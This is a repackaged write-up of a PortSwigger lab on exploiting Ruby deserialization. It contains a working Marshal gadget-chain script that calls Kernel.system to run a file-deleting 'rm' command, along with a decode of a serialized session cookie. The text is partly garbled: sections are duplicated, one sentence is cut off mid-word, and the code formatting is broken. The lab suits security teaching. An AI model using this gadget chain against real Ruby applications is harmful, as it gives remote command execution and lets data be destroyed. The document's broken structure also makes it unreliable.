# Exploiting Ruby deserialization using a documented gadget chain

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A19AC46F04756E4`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Insecure-Deserialization/Deserial-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting Ruby deserialization using a documented gadget chain! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting Ruby deserialization using a documented gadget chain! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting Ruby deserialization using a documented gadget chain and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

burpsuite, file

## Phases

### exploitation: Exploitation

Login as user wiener: Burp Suite HTTP history: When we successfully logged in, it'll set a new session cookie: It seems like it's encoded in base64. Let's decode that: As you can see, the decoded output is a ruby serialized object. It contains object User, attribute 1 username, and attribute 2 access_token. Let's google "ruby deserialization gadget chain": In this blog, it explained how to construct Ruby deserialization gadget chains very well, I strongly recommend you read through all of it. Al

```bash
╭─root at siunam in ~/ctf/Portswigger-Labs/Insecure-Deserialization 2023-01-12 - 14:18:33
╰─○ echo 'BAhvOglVc2VyBzoOQHVzZXJuYW1lSSILd2llbmVyBjoGRUY6EkBhY2Nlc3NfdG9rZW5JIiVzNTh0b2t0NHZ1NDVmNWRqcHdheDFxajVqMXF4YXpwMAY7B0YK' | base64 -d | xxd
00000000: 0408 6f3a 0955 7365 7207 3a0e 4075 7365  ..o:.User.:.@use
00000010: 726e 616d 6549 220b 7769 656e 6572 063a  rnameI".wiener.:
00000020: 0645 463a 1240 6163 6365 7373 5f74 6f6b  .EF:.@access_tok
00000030: 656e 4922 2573 3538 746f 6b74 3476 7534  enI"%s58tokt4vu4
00000040: 3566 3564 6a70 7761 7831 716a 356a 3171  5f5djpwax1qj5j1q
00000050: 7861 7a70 3006 3b07 460a                 xazp0.;.F.
```

**Expected:** BAhvOglVc2VyBzoOQHVzZXJuYW1lSSILd2llbmVyBjoGRUY6EkBhY2Nlc3NfdG9rZW5JIiVzNTh0b2t0NHZ1NDVmNWRqcHdheDFxajVqMXF4YXpwMAY7B0YK
...
require 'base64'

# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")

n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Insecure-Deserialization/Deserial-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Insecure-Deserialization/Deserial-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
